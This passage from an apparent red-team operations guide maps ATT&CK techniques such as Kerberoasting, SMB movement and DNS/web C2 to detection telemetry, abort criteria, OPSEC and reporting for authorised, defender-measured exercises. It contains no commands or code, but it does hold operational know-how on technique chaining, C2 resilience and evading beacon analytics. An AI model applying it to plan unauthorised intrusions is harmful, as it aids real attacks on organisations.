| Privilege Escalation | TA0004 | How is higher privilege obtained? | Abuse Elevation Control Mechanism T1548, Exploitation for Privilege Escalation T1068, Valid Accounts T1078 | Security 4672, EDR privilege telemetry, IdP privilege grants |
| Defense Evasion | TA0005 | How is visibility or enforcement reduced? | Impair Defenses T1562, Obfuscated Files or Information T1027, Masquerading T1036, Process Injection T1055 | EDR tamper events, Sysmon 25, AMSI / ETW health |
| Credential Access | TA0006 | How are secrets obtained? | OS Credential Dumping T1003, Steal or Forge Kerberos Tickets T1558, Brute Force T1110 | Sysmon 10 (LSASS access), Security 4768/4769 anomalies, EDR credential-theft rules |
| Discovery | TA0007 | How is the internal environment mapped? | Account Discovery T1087, Remote System Discovery T1018, Network Share Discovery T1135, System Information Discovery T1082 | LDAP telemetry, Sysmon 1/3, DC directory-access auditing |
| Lateral Movement | TA0008 | How is reach extended to other systems? | Remote Services T1021 (SMB T1021.002, RDP T1021.001, WinRM T1021.006), Use Alternate Authentication Material T1550 | Security 4624 by logon type, Sysmon 3, firewall flows |
| Collection | TA0009 | How is objective data gathered? | Data from Local System T1005, Data from Network Shared Drive T1039, Archive Collected Data T1560 | File-access auditing (4663), DLP, Sysmon 11 |
| Command and Control | TA0011 | How is control maintained? | Application Layer Protocol T1071, Encrypted Channel T1573, Ingress Tool Transfer T1105 | Proxy / DNS logs, Sysmon 3/22, TLS metadata |
| Exfiltration | TA0010 | How does data leave (simulated only in scope)? | Exfiltration Over C2 Channel T1041, Exfiltration Over Web Service T1567 | Egress proxy, CASB, DLP egress rules |
| Impact | TA0040 | What controlled proof closes the objective? | Inhibit System Recovery T1490 and Data Destruction T1485 are PROHIBITED by default; use marker placement only unless separately authorised with white-cell observation | File integrity, backup console, application audit |

### Technique families by stage — expanded variants, conditions, and detection
Each row is one variant. Conditions state when the variant is realistic for the emulated profile; the detection column is the defender surface that must be measured for that variant. No variant is executed without its detection hypothesis written first (see Phase 1B).

| Stage | Variant | Conditions / preconditions | Chaining notes | Detection surface (telemetry + analytic idea) |
|---|---|---|---|---|
| Access | Spearphishing Attachment T1566.001 | Target population uses the file type daily; mail gateway permits the type | Chains to User Execution T1204.002, then Execution T1059 | Mail gateway verdict + sandbox detonation; Sysmon 1 Office spawning script host / child process; user-report rate |
| Access | Spearphishing Link T1566.002 | Organisation authenticates via web IdP; lookalike risk reviewed legally | Chains to credential capture or session handling only as scoped; then Valid Accounts T1078 | Proxy click telemetry, IdP first-seen ASN / impossible travel, FIDO / phishing-resistant MFA coverage report |
| Access | Valid Accounts: External T1078 (cloud) | Credential obtained via scoped method or granted for assumed breach | Chains to Discovery in cloud control plane, then Collection | IdP sign-in logs (Entra ID SignIns / CloudTrail equivalent), impossible travel, first-seen device |
| Access | Exploit Public-Facing Application T1190 | In-scope application with known, lab-validated flaw class | Chains to web-shell-equivalent marker or service-account context | WAF request anomalies, application error logs, EDR child process of web worker |
| Access | Supply-chain / trusted connection T1199 | Supplier access path explicitly in scope with supplier permission | Chains to Valid Accounts via vendor account | Vendor account monitoring, jump-host session recording, first-seen source for vendor identity |
| Execution | PowerShell T1059.001 | PowerShell not constrained for the user population under test | Chains to Discovery and C2; high base rate — pair with parentage | PowerShell Script Block Logging 4104, AMSI telemetry, Sysmon 1 parent = Office / browser |
| Execution | Windows Command Shell T1059.003 | Ordinary user tooling includes shell access | Chains to LOLBin discovery sequences | Sysmon 1 command-line logging; analytic on shell spawned by non-shell parent |
| Execution | Scheduled Task T1053.005 (execution use) | Task creation permitted for the operating identity | Also Persistence when reboot survival is the goal; register separately | Security 4698, Sysmon 1 for task host, Task Scheduler Operational log |
| Escalate | Kerberoasting concept T1558.003 (credential access overlap) | Service accounts with weak, crackable service ticket encryption in lab-validated scope | Chains offline — no further target contact until a credential is proven in lab | Security 4769 with RC4 (0x17) ticket encryption, unusual SPN request volume per user |
| Escalate | Unconstrained / constrained delegation abuse concept | Delegation misconfiguration confirmed by directory review first | Chains to Lateral Movement as the impersonated identity | Directory change auditing, 4624 with impersonated identity from unusual host |
| Move | SMB / Admin Shares T1021.002 | Admin share reachable; operating identity has admin on target | Chains to Execution via service or task on target host | 4624 Type 3 + 5140 share access + Sysmon 1 service host child on target within short window (correlation) |
| Move | RDP T1021.001 | RDP permitted between segments under test | Chains to interactive Discovery; high visibility — spend noise deliberately | 4624 Type 10, Terminal Services logs, first-seen user-host RDP pairing |
| Move | WinRM T1021.006 | WinRM enabled for administration in the environment | Chains to PowerShell remoting execution telemetry | WinRM Operational log, 4104 on target, Sysmon 1 wsmprovhost child processes |
| Collect | Network Share Discovery + Collection T1135 / T1039 | Shares reachable from operating identity | Chains to staging T1074.001 then simulated exfiltration if scoped | 5140/5145 share access volume, first-seen share per user, DLP content rules on marker |
| C2 | Application Layer Protocol: Web T1071.001 | Egress via proxy is the normal business path | Long-haul vs short-haul separation; see C2 design tables | Proxy destination rarity per host role, beacon-interval regularity analytic, TLS fingerprint inventory |
| C2 | DNS T1071.004 | DNS egress not fully proxied / logged centrally in target design | Low bandwidth; suitable only for long-haul signalling concepts | DNS query volume and entropy per host (Sysmon 22 / resolver logs), first-seen domain |
| Exfiltrate (simulated) | Exfiltration Over Web Service T1567 | Only with synthetic marker data and agreed volume cap | Terminal step; white cell notified before start | CASB upload to first-seen service, DLP egress, proxy bytes-out anomaly per host |

### Objective-based operation archetypes
| Archetype | Objective sentence pattern | Starting position | Proof standard | Primary risk controlled |
|---|---|---|---|---|
| Crown-jewel data access | Prove controlled read of [store] sample without bulk copy | External or assumed breach, per sponsor choice | Marker / single redacted sample + timestamps | Data-handling breach — minimum sample rule |
| Identity-plane control | Obtain and hold [defined admin capability] for [period] | Assumed breach standard user | Capability demonstrated on test object only | Lockout / directory damage — test objects pre-created |
| Financial-process abuse (simulated) | Reach the point where [test transaction] could be submitted, without submitting a real one | Assumed breach finance-adjacent user | Screenshot at pre-submit step + white-cell witness | Real financial movement — hard stop before submit |
| OT-adjacent reachability (marker only) | Place a marker in [isolated segment] and remain undetected for [period] | External | Marker presence verified with segment owner | Safety — no interaction with control systems, ever |
| Detection-process validation | Trigger the full IR process and measure it end to end | Granted foothold + one deliberate noisy action | IR ticket timeline vs operator timeline | Alert fatigue — single calibration action, not a flood |
| Insider-threat simulation | As a [role] insider, access [out-of-role data] using only granted tools | Granted insider identity | Access log + marker proof | Privacy / labour law — legal review mandatory |

### Chaining and branch logic
| Situation | Branch decision | Logging requirement | Defender-measurement note |
|---|---|---|---|
| Primary access path blocked by a control | Record as positive finding; pivot to branch path only if profile would plausibly do so | Log blocking control, evidence, and time | Blocked path counts in coverage denominator |
| Foothold lands on wrong segment / wrong privilege | Pause, reassess against objective map; do not improvise escalation | Log landing context fully | Discovery measurement starts from actual, not intended, position |
| Detection alert confirmed via white cell | Continue per pre-agreed branch (hold tempo; do not accelerate) | Log alert time from defender record | Enables honest MTTC measurement |
| Credential obtained is out-of-scope population | Do not use; report to white cell and continue without it | Log discovery, non-use decision | Scope discipline is itself reported |
| Objective reached earlier than planned | Freeze at objective; notify white cell; do not extend without amendment | Log early-arrival timestamps | Early success does not authorise extra scope |
| Path requires a prohibited tactic to proceed | Stop that path; record as constrained result | Log constraint and its effect | Report distinguishes defender success from scope constraint |

### C2 resilience and failure modes — expanded
| Failure mode | Cause pattern | Operator response (concept) | Defender opportunity it creates |
|---|---|---|---|
| Single domain / address blocked at proxy | No fallback layer designed | Activate pre-built fallback; log activation time | Block event + fallback first-seen destination are both high-value alerts |
| Redirector fingerprinted and blocked | Reused infrastructure across operations | Retire redirector; backend never exposed | Infrastructure reuse links operations — TI finding |
| Beacon regularity detected by analytic | Fixed interval, no jitter matched to profile | Move to profile-realistic jitter / long-haul only | Interval-regularity analytic is a durable detection; report it as such |
| Egress protocol blocked after policy change mid-operation | Environment changed during window | Pause and re-validate egress in coordination with white cell (no blind retry storm) | Retry storms are themselves a detection; discipline preserves measurement |
| Operator error exposes backend address | Direct connection bypassing redirector | Isolate backend, snapshot, rebuild from inventory | Backend address in proxy logs is a critical defender artefact |
| Clock skew between operator and defender logs | Unsynchronised time sources | Halt measurement claims until skew is quantified | Timeline appendix must state skew; unquantified skew invalidates MTTD |

### OPSEC failure case studies — from public post-mortems and reporting
These are generalised lessons drawn from publicly reported incidents and post-mortems. They are included so operators recognise the failure pattern before repeating it, and so defenders know which artefacts historically exposed operations (both criminal and authorised).

| Case pattern | What happened (public record summary) | OPSEC failure | Artefact that exposed it | Lesson for authorised operations |
|---|---|---|---|---|
| SolarWinds / SUNBURST (2020), attributed to APT29 (G0016) | Supply-chain compromise via build-system intrusion; long dwell before discovery by FireEye | (Adversary side) eventual detection via anomalous identity behaviour, not the implant itself | IdP / identity anomaly: unusual MFA device enrolment reported publicly by FireEye and Microsoft | Identity telemetry outlives implant stealth; operations must assume IdP logs are the durable record |
| Capital One breach (2019), public court and regulator records | SSRF against cloud metadata, then broad storage access | Excessive, rapid collection far beyond any plausible single-purpose need | CloudTrail volume and first-seen API patterns | Collection tempo and breadth are detections in themselves; minimum-sample rule is an OPSEC control |
| Target breach (2013), public post-mortems | Entry via HVAC vendor credentials, then movement to POS segment | Trusted third-party path with weak segmentation monitoring | Vendor account used from unusual context; segmentation gap | Supplier paths need the same identity analytics as staff paths |
| Authorised-operation pattern: infrastructure reuse (recurring in vendor red-team retrospectives) | Domains / certificates reused across clients or operations | Cost-saving reuse links operations and burns all of them together | Certificate Transparency logs and passive DNS linking operations | One operation, one infrastructure set; teardown includes certificates and domains |
| Authorised-operation pattern: help-desk confusion (recurring in TIBER-EU / TLPT lessons-learned reporting) | Simulated phishing coincided with a real incident; SOC could not separate them | Deconfliction channel existed but was not staffed at the moment of overlap | White-cell contact delay recorded in exercise log | Deconfliction is a staffed function with a rota, not a phone number on paper |

### Safety and abort criteria — expanded decision table
| Trigger | Immediate action | Who decides | Resume condition |
|---|---|---|---|
| Real incident declared in same environment | Freeze all operator action; preserve logs; contact white cell | White cell lead | White cell confirms separation or operation ends |
| Unexpected outage plausibly linked to an action | Stop the action class; report symptoms with timestamps | Operation lead + white cell jointly | Root cause understood and sponsor accepts resume |
| Out-of-scope system or data reached | Stop, do not explore further, record exactly what was seen | Operation lead | Sponsor amendment in writing, or path abandoned |
| Staff distress from simulation | Stop that simulation thread immediately | White cell | Sponsor + HR / legal review before any similar thread |
| Evidence of prior real compromise discovered | Stop advancing on that thread; preserve evidence untouched | White cell + sponsor | Handed to IR as a real incident; operation re-planned around it |
| Law enforcement / regulator involvement | Full stop | Sponsor / legal | Legal clearance in writing |
| Cleanup step fails on any host | Halt close-out; host stays in register as open | Operation lead | Verified removal with white cell, host by host |
| Measurement integrity lost (clock skew, log loss) | Continue only if sponsor accepts unmeasured operation, recorded | Sponsor | Otherwise pause until logging restored |

### Adversary grounding
Real actor tradecraft for this class, anchored to MITRE ATT&CK Groups and Software. Emulation selects from documented behaviour only; where reporting is thin, the plan says so instead of inventing procedure detail.

| Group (ATT&CK ID) | Documented tradecraft relevant to advanced operations | Techniques most cited in ATT&CK for the group | Emulation value | Detection emphasis it justifies |
|---|---|---|---|---|
| APT29 / Cozy Bear / Midnight Blizzard (G0016) | Long-dwell espionage, supply-chain compromise (SolarWinds), well-resourced identity abuse, cloud and on-prem blending | Valid Accounts T1078, Supply Chain Compromise T1195, Phishing T1566, OS Credential Dumping T1003 | Gold standard for patient, objective-first emulation in government / NGO-like targets | IdP anomaly detection, MFA enrolment auditing, supply-chain integrity |
| APT28 / Fancy Bear / Forest Blizzard (G0007) | Credential phishing at scale, VPN / edge exploitation, rapid exploitation of public vulnerabilities | Spearphishing T1566.002/.003, Exploit Public-Facing Application T1190, Valid Accounts T1078 | Tests edge-device and credential-harvesting resilience | Edge device logging, credential-phishing-resistant MFA |
| FIN7 / Carbon Spider (G0046) | Financially motivated, highly organised; front-company history; POS and later ransomware-adjacent operations; strong social engineering | Phishing T1566, Command and Scripting Interpreter T1059, Remote Services T1021 | Best fit for retail / hospitality / finance objective emulation | Mail + endpoint correlation, service-account monitoring |
| Lazarus Group (G0032) | State-linked, financially motivated operations including cryptocurrency theft and destructive elements historically | Phishing T1566, Supply Chain Compromise T1195, Data Destruction T1485 (historical, never emulated destructively) | Tests financial-process and supplier controls; destructive elements are described, never executed | Financial workflow controls, supplier verification |
| Volt Typhoon (G1017) | Pre-positioning in critical infrastructure using living-off-the-land techniques, minimal custom tooling | Valid Accounts T1078, Living-off-the-land via T1059 / T1047 families, Discovery T1018 | Tests LOTL detection — the hardest discovery problem | LOLBin baselining, edge-device credential hygiene |
| Scattered Spider / Octo Tempest (G1015) | Help-desk social engineering, MFA fatigue / SIM-related identity abuse, rapid cloud identity takeover | Phishing T1566, Multi-Factor Authentication Request Generation T1621, Valid Accounts T1078 (cloud) | Tests human identity processes, not just technology | Help-desk verification procedure, IdP conditional access |
| Software: Cobalt Strike (S0154) | Commercial adversary-simulation framework widely abused by real actors; ATT&CK Software page documents broad technique coverage | C2 T1071, Process Injection T1055, Valid Accounts T1078 among many | Using the same framework class as actors is realistic; its default artefacts are also the most hunted | Beacon analytics, named-pipe and process-injection hunts |
| Software: Mimikatz (S0002) | Credential-dumping tool documented across many groups in ATT&CK | OS Credential Dumping: LSASS Memory T1003.001 | Credential-access emulation standard; also the most detected — a calibration point | Sysmon 10 LSASS access analytic, Credential Guard coverage |

Contradiction note (resolved): vendor naming for the same cluster differs (for example APT29 = Cozy Bear = Midnight Blizzard). This file resolves all references to the ATT&CK Group ID as the join key and treats vendor names as aliases only. A second recurring contradiction — whether Lazarus is one group or an umbrella — is resolved by treating G0032 as an umbrella cluster and never attributing a specific procedure to it without a campaign-level source.

Proven-in-the-wild vs lab-only distinction: every technique in the table above is proven in the wild per ATT&CK procedure examples. By contrast, novel chaining invented by the operating team for a specific environment is lab / operation-only until observed — the report must label it as team-devised, not adversary-documented.

### Human-layer operations — design and guardrails
Human-targeted simulation is the highest legal and ethical risk in any operation and requires its own written approval thread, separate from technical scope.

| Simulation type | Approval required | Guardrails | Detection / measurement surface |
|---|---|---|---|
| Phishing simulation (T1566) | Sponsor + legal; population enumerated | No credential harvesting beyond scoped proof; no distressing content; immediate landing-page disclosure after proof where policy requires | Gateway verdict, click / report rates, IdP follow-on telemetry |
| Help-desk social engineering | Sponsor + help-desk leadership via white cell only | No targeting of named individuals without explicit approval; no recording without consent review | Verification-procedure adherence record (white-cell observed) |
| Physical access attempt | Facilities + legal + sponsor; locations enumerated | No tailgating of staff who object; no entry to safety-critical areas; identification carried for challenge | Badge logs, guard challenge record, CCTV review (with permission) |
| Voice phishing (vishing) | Sponsor + legal; numbers enumerated | No financial instruction to real accounts; calls logged by white cell | Recipient report rate, procedure adherence |
| Executive targeting | Explicit sponsor decision recorded (protected population by default) | Separate risk acceptance signature | As per technique used |

Failure modes specific to the human layer:
| Failure | Cause | Prevention |
|---|---|---|
| Simulation coincides with real phishing campaign | No deconfliction check against live mail telemetry | White cell checks live campaigns before each send wave |
| Staff member targeted repeatedly across operations | No cross-operation targeting register | White cell maintains a protected / cooldown register |
| Lure content causes genuine distress | Content not reviewed for distress standard | All lures pass sponsor + HR review before use |
| Results reported by individual name punitively | Report design error | Report by population and rate, never as a name-and-shame list |

### Cloud and identity-plane operations — expanded families
Modern objectives increasingly live in the identity and cloud control planes rather than on a file server. The families below are planned with the same evidence standard.

| Family (concept) | ATT&CK anchor | Preconditions | Telemetry that must be measured | Analytic idea |
|---|---|---|---|---|
| Cloud account discovery | Discovery T1580 / T1087.004 (cloud accounts) | Valid cloud identity in scope | Cloud audit log (CloudTrail / Activity Log / equivalent) API call inventory | First-seen API calls per identity; enumeration burst pattern |
| Cloud storage collection (marker only) | Collection T1530 | Read permission on the marker bucket / container only | Storage access logs + cloud audit | Marker-object read by non-owner identity |
| Persistence via identity federation / app registration | Persistence T1098 (Account Manipulation) family | Permission to register or modify an application — test tenant or test app only | IdP audit: app registration, credential addition, consent grants | New credential on existing app by unusual identity |
| Token / session misuse concept | Valid Accounts T1078 + Steal Application Access Token T1528 (concept level) | Granted test session only; no theft from real users | IdP token-use logs, device / ASN binding | Token used from second device / ASN within session lifetime |
| SaaS inbox rule persistence concept | Persistence T1137 family / T1114.003 (email forwarding rule concepts) | Test mailbox only | Mailbox audit: rule creation events | New forwarding / redirect rule on test mailbox |
| CI/CD pipeline path concept | Supply Chain / Execution via trusted automation | Test repository / test pipeline only | Pipeline audit logs, runner identity logs | Pipeline modification by non-owner; first-seen runner egress |

Cloud-specific safety rules:
- Test tenants and test subscriptions are preferred over production tenants for any persistence or federation change.
- Every cloud change is recorded with its exact revert step at creation time, in the cleanup register.
- Cloud audit log latency is measured and stated; a "not detected" claim is invalid until log latency for that service is known.
- Cost-generating actions require a sponsor-agreed cap; runaway resource creation is an abort trigger.

### Endpoint and network discovery — pacing variants
| Discovery variant | Noise | Information yield | When the profile justifies it | Detection surface |
|---|---|---|---|---|
| Passive only (directory + observed traffic) | Very low | Slow, partial map | Long-dwell profiles (APT29-like) | LDAP / directory telemetry only |
| Throttled active (spread over hours) | Low | Good map, realistic tempo | Default for most operations | Rate-based analytics should still fire on baselining |
| Burst active (minutes) | High | Fast map, unrealistic for patient profiles | Only for smash-and-grab profiles (ransomware affiliates) or as a deliberate calibration probe | Volume alerting; useful as a detection calibration point |
| Living-off-the-land only | Low | Moderate; limited to native tooling views | Volt Typhoon-like LOTL profiles | LOLBin command-line baselining |

### Infrastructure OPSEC — certificate, domain, and hosting hygiene
| Artefact | Hygiene rule | Exposure if ignored |
|---|---|---|
| Domains | Fresh per operation; aged only if profile requires and legally obtained | Passive DNS links operations and clients |
| TLS certificates | Fresh per operation; transparency logs assumed public | CT log search links infrastructure before the operation starts |
| Hosting | Compartmented per layer; no shared backend across operations | One burn maps every operation on the host |
| Redirector rules | Only expected paths / methods forwarded; all else dropped and logged | Scanner traffic reaching the backend fingerprints it |
| Operator access | Separate credentials per operator; full operator-action audit | Unattributable operator actions destroy evidence quality |
| Teardown | Domains released / parked per policy, certificates revoked where applicable, hosts wiped per inventory | Residual infrastructure abused by third parties in the operator's name |

## Tooling
> [!TIP]
> Tooling is described by role. Use the engagement's approved toolset only; never assume a specific local installation or path.

| Role | Capability needed | Selection notes |
|---|---|---|
| Operation log | Timestamped, append-only activity record | Single source of truth for correlation |
| C2 framework (concept) | Tasking, session management, logging | Choose for logging quality and OPSEC controls |
| Redirector host | Traffic filtering and forwarding | Minimal services, fully logged |
| Passive recon tooling | Public data collection and organisation | No target contact in this phase |
| Network mapper | Host and service discovery when permitted | Rate-limited to scope and window |
| Credential analysis (lab) | Offline analysis of lawfully obtained material | Lab only, never on target systems |
| Visualisation | Path diagram and timeline building | Updated live during the operation |
| Evidence store | Encrypted, access-controlled repository | Chain of custody recorded per item |
| Cleanup verifier | Host checks against the cleanup register | Run jointly with the white cell |

Terminal working practices:
- Keep one terminal per context: infrastructure, target session, and notes.
- Prefix recorded commands with timestamps in the operation time zone.
- Save raw output for key actions; summaries alone are not evidence.
- Name files by date, phase, and host so sorting reconstructs the story.
- Never paste target data into personal notes, chats, or tickets.
- Script repetitive logging, never repetitive exploitation.
- Verify tool versions at operation start and record them in the log.

C2 framework concepts the operator must understand:
- Session model: how agents check in, how tasks queue, how results return.
- Listener model: which component receives connections and what it logs.
- Profile model: how traffic is shaped and which parts defenders can fingerprint.
- Module model: how capabilities load, and what artefacts loading leaves behind.
- Operator model: roles, multi-operator locking, and audit of operator actions.
- Extension model: how community additions are vetted before use in an operation.

### Operator roles and competency matrix
| Role | Core responsibilities | Minimum competency evidence | May NOT do |
|---|---|---|---|
| Operation lead | Objective, plan, branch decisions, sponsor contact | Led or co-led a prior full operation; ATT&CK fluency | Operate and approve own scope changes |
| Operator | Execute planned techniques within noise budget | Demonstrated lab proficiency per technique family | Improvise unplanned techniques without lead approval |
| Infrastructure engineer | C2 layers, redirectors, logging, teardown | Lab-built and tore down the full chain unaided | Hold objective data on infrastructure hosts |
| Scribe | Contemporaneous operation log, timeline, evidence custody | Logging discipline proven in prior exercise | Reconstruct logs from memory after the fact |
| White cell liaison | Deconfliction, stop authority, defender separation | Direct sponsor mandate; staffed rota membership | Leak operation detail to defenders at large |
| Safety observer (physical / human threads) | Distress and safety monitoring with stop authority | Briefed on abort triggers for that thread | Continue a thread after a distress signal |

### Engagement economics and scoping honesty
| Scoping claim | Honest version | Why it matters |
|---|---|---|
| "Full APT emulation in two weeks" | Selected techniques from the profile, executed well, with measurement | Full-profile emulation takes months; overclaiming destroys report credibility |
| "We tested all of ATT&CK" | We tested the listed techniques; coverage map attached | Matrix completion is not an objective |
| "Undetected means undefended" | Undetected on the executed path, in the executed window, at the executed tempo | Detection is path- and tempo-dependent |
| "Detected means secure" | Detected on this path; branch paths and retest results attached | One detection does not generalise |
| Duration under one week for a dwell-based objective | Dwell claims are invalid; restate as access-path validation | Low-and-slow detection cannot be measured in days |

### Second walkthrough — Purple replay of a lateral-movement step (detection tuning in the open)
Context: during the live operation, an SMB lateral-movement step (T1021.002) was logged but not alerted. The purple session replays it openly to build the missing analytic.

| Replay step | Action | Observation | Tuning decision |
|---|---|---|---|
| 1 | Defenders confirm raw events exist: 4624 Type 3 on target, 5140 share access, Sysmon 1 on both hosts | All three present within a 90-second window | Data exists; the gap is correlation, not collection |
| 2 | Red re-executes the identical movement between the same lab-designated hosts | Events reproduce identically | Proof is stable; analytic can be built against it |
| 3 | Blue drafts correlation: 4624 Type 3 + ADMIN$ access + first-seen user-host pair within 5 minutes | Draft fires on replay events | Candidate analytic accepted for testing |
| 4 | Draft run against 14 days of benign admin baseline | Fires 3 times, all legitimate admin tooling from known jump hosts | Add jump-host + admin-tool allowlist scoped by host pair |
| 5 | Red re-executes a third time from a non-jump host | Analytic alerts in 2 minutes | Gap closed for this variant; recorded in coverage matrix |
| 6 | Variant test: same movement via RDP (T1021.001) instead | Not covered by the SMB analytic (expected) | Separate RDP first-seen analytic created; no false claim of general coverage |

Lesson: purple replay converts one blind step into one proven analytic plus an honest statement of what it does not cover. That honesty is the product.

### Retest design
| Retest type | Design | Proves | Does not prove |
|---|---|---|---|
| Same-path retest | Identical technique, identical hosts class | The specific fix works | General coverage |
| Variant retest | Same tactic, different technique | Family-level coverage | Untested families |
| Blind retest | New operation, defenders uninformed beyond white cell | Operational detection under realistic conditions | Anything about unexecuted paths |
| Tabletop retest | Walk the timeline without execution | Process and escalation readiness | Telemetry coverage |

## Evidence & reporting
Reporting follows one chain for every result: Evidence -> Finding -> Path.

Evidence rules:
- Every claim links to a timestamped artefact: log, screenshot, output, or record.
- Timestamps use one time zone throughout, stated on the report cover.
- Screenshots show host, user context, and clock where the finding depends on them.
- Samples are minimal, redacted for personal data, and stored in the evidence store.
- Operator logs and defender telemetry are correlated, not merged or altered.

Finding format:
| Field | Content |
|---|---|
| Title | The control failure or success, in plain language |
| Evidence | Artefact references with timestamps |
| Finding | What the evidence proves, stated without exaggeration |
| Path | The step sequence an adversary used, and where it could break |
| Detection | What fired, what did not, and measured response times |
| Impact | Business meaning if a real adversary reached the same point |
| Recommendation | Specific control change, with a proposed owner |
| Retest | How the fix will be validated and by when |

Path reporting:
- Present the full attack path as numbered steps with timestamps.
- Mark each step: detected, detected late, not detected, or blocked.
- Mark each step's control owner so remediation lands with the right team.
- Include abandoned paths and why they failed — blocked paths are positive findings.
- Separate "could have gone further" analysis from what was actually done.

Severity guidance:
- Rate by objective impact and detection gap together, not by technique novelty.
- A quiet path to the objective outranks a loud path to a minor system.
- A control that detected but was ignored is a process finding, not a tooling finding.
- Repeat findings from prior operations are escalated one level by default.

Deliverables:
1. Executive summary: objective, outcome, and the three most important fixes.
2. Full technical report in Evidence -> Finding -> Path format.
3. Timeline appendix aligning operator and defender clocks.
4. Attack path diagram with detection status per step.
5. Cleanup attestation signed with the white cell.
6. Retest plan with owners and dates.

## Defence notes
This operation exists to make defence measurably better. Design for that.
- Give defenders fair conditions: real telemetry, normal staffing, no planted hints.
- Measure mean time to detect and mean time to contain per phase, not overall.
- The best outcome for the organisation may be the red team failing early.
- Recommend detections for the path actually used, not generic best practice.
- Prioritise detections that catch families of behaviour over single indicators.
- Indicators age fast; behavioural coverage survives the next operation.
- Where a control worked, say so with evidence — defenders need proof of value too.
- Feed every technique used into threat hunting hypotheses for the next quarter.
- Agree which artefacts defenders may keep as training material, and sanitise the rest.
- A retest that only checks the original path invites gaming; vary the retest path.

High-value detection investments this work usually justifies:
- Centralised identity logging with anomaly alerting on logon patterns.
- Command-line and script-block logging retained long enough to hunt retroactively.
- Egress monitoring that baselines destinations per host role.
- Directory change auditing with alerting on privilege group membership.
- A user reporting channel for suspicious messages that is actually staffed.

### Sector notes — how objectives change by environment
| Sector pattern | Objective emphasis | Special constraint |
|---|---|---|
| Financial services | Payment-process integrity, identity-plane control, TLPT-style objectives under DORA where applicable | Regulator frameworks may mandate control-team structure and purple phase |
| Healthcare | Clinical-system reachability (marker only), medical-record store access proof | Patient safety: clinical systems are fragile assets by default; no action that could affect care delivery |
| Critical infrastructure / OT-adjacent | Segmentation proof between IT and OT-adjacent segments | No interaction with control systems; marker and observation only, with segment owner present |
| SaaS / technology | Cloud identity, CI/CD path, customer-tenant separation proof | Multi-tenancy: any cross-tenant proof uses test tenants only |
| Retail / hospitality | POS-adjacent segmentation, service-account hygiene (FIN7 pattern) | Payment data is never-touch tier; proof uses markers in adjacent segments |
| Government / public sector | Long-dwell espionage emulation (APT29 pattern), supply-chain integrity | Classification handling rules govern evidence storage and audience |

### Evidence handling — chain of custody detail
| Custody event | Record required | Verification |
|---|---|---|
| Artefact created | Creator, timestamp, host, hash where applicable | Scribe log entry at creation time |
| Artefact moved to evidence store | Mover, timestamp, destination | Store access log matches scribe entry |
| Artefact viewed by report writer | Viewer, timestamp | Store access log |
| Artefact redacted for report | Redactor, reason, original retained unaltered | Original hash unchanged |
| Artefact shared with vendor (only if authorised) | Approver, recipient, exact items | Authorisation record names the vendor |
| Artefact destroyed at retention end | Destroyer, method, witness (white cell) | Destruction certificate filed with report |

### Detection engineering handoff — what good looks like
| Handoff item | Minimum standard | Anti-pattern |
|---|---|---|
| Technique list | ATT&CK IDs + procedure summary + timestamps per technique | Narrative-only description with no IDs |
| Telemetry map | Per technique: which source saw it, which did not | Single "detected / not detected" flag |
| Tuned analytics | Analytic logic + baseline tested + false-positive notes | Rule name with no logic or test result |
| Hunt hypotheses | One hypothesis per blind technique, with data source named | Generic "hunt for IOCs" |
| Retest plan | Varied path, named owner, date | Same-path-only retest on an announced date |

### Outdated and constrained approaches — flagged honestly
| Approach | Status under current defaults | Note |
|---|---|---|
| Untargeted mass phishing as "red teaming" | Outdated as an advanced-operation method | Measures mail filtering, not adversary emulation; use targeted, profile-matched lures only |
| Single-path, single-C2 design | Outdated | Collapses on first proxy block; layered C2 is the baseline expectation |
| "Get domain admin" as a standalone objective | Outdated framing | No business meaning; restate as the capability or data the privilege protects |
| Log clearing / evidence destruction as a routine step | Prohibited by default | Only as a separately authorised, white-cell-observed control test, if ever |
| Destructive impact techniques (T1485, T1490) as proof | Prohibited by default | Marker placement proves reach without harm; destruction proves nothing extra |

### Glossary — operation terms as used in this file
| Term | Meaning in this file |
|---|---|
| White cell / control team | The small, sponsor-mandated group that knows the operation is running, holds stop authority, and runs deconfliction |
| Noise budget | The per-phase allowance for defender-visible activity, agreed in planning and spent deliberately |
| Burn | Defender identification of an infrastructure element, account, or channel, requiring its retirement |
| Dwell time | Elapsed time between initial access and detection or objective completion, measured per segment |
| Marker | A benign, uniquely identifiable artefact placed or read to prove reach without real impact |
| Calibration probe | A deliberately known-noisy action used to distinguish blind detection from slow detection |
| Branch plan | The pre-agreed continue / pivot / withdraw options at each decision point |
| Cleanup register | The live list of every artefact, account, persistence mechanism, and change, each with its removal step and proof |

### Decision log — template fields
| Field | Content |
|---|---|
| Decision ID and timestamp | Sequential ID, operation time zone |
| Decision | What was decided, in one sentence |
| Options considered | Including the rejected options and why |
| Decider | Named role (lead / sponsor / white cell) |
| Scope effect | None / amendment reference if scope changed |
| Measurement effect | How the decision changes MTTD / coverage interpretation |

## Common mistakes
- Starting with techniques and inventing an objective to justify them afterwards.
- Confusing a penetration test report with a red team report; the audiences differ.
- Building single-node C2 that collapses the first time a proxy blocks it.
- Exposing the backend server directly because redirectors felt like overhead.
- Reusing infrastructure, domains, or accounts across operations or clients.
- Moving fast early and loudly, then claiming stealth for the operation as a whole.
- Collecting far more data than the objective proof requires.
- Leaving persistence, test accounts, or tools behind after the closing meeting.
- Logging from memory at the end of the day instead of contemporaneously.
- Screenshots with no host, user, or time context offered as proof.
- Hiding a scope breach or accidental impact from the white cell.
- Reporting only successes and quietly dropping the paths defenders blocked.
- Treating the SOC as an opponent to humiliate rather than the customer of the work.
- Promising attribution-grade adversary emulation from a two-week exercise.
- Skipping the joint lessons-learned session because the report was delivered.

### Detection outcome reporting — worked measurement table (illustrative)
| Step | Technique | First operator action | First defender-visible event | First alert | Containment | Outcome class |
|---|---|---|---|---|---|---|
| Access | T1566.001 | Day 1 09:02 | Day 1 09:03 (gateway log) | Day 1 09:47 (triage) | Day 1 10:20 (host isolated) | Detected-and-acted |
| Discovery | T1087.002 | Day 1 11:10 | Day 1 11:10 (LDAP log) | None | None | Logged, not detected |
| Movement | T1021.002 | Day 2 08:15 | Day 2 08:15 (4624) | Day 2 08:16 (correlation) | Day 2 08:40 | Detected-and-acted |
| Collection | T1005 | Day 2 09:30 | Day 2 09:30 (4663 canary) | Day 2 09:41 | N/A (objective frozen) | Detected-and-acted |
| C2 | T1071.001 | Day 1 09:20 | Day 1 09:20 (proxy log) | None | None | Logged, not detected |

> [!WARNING]
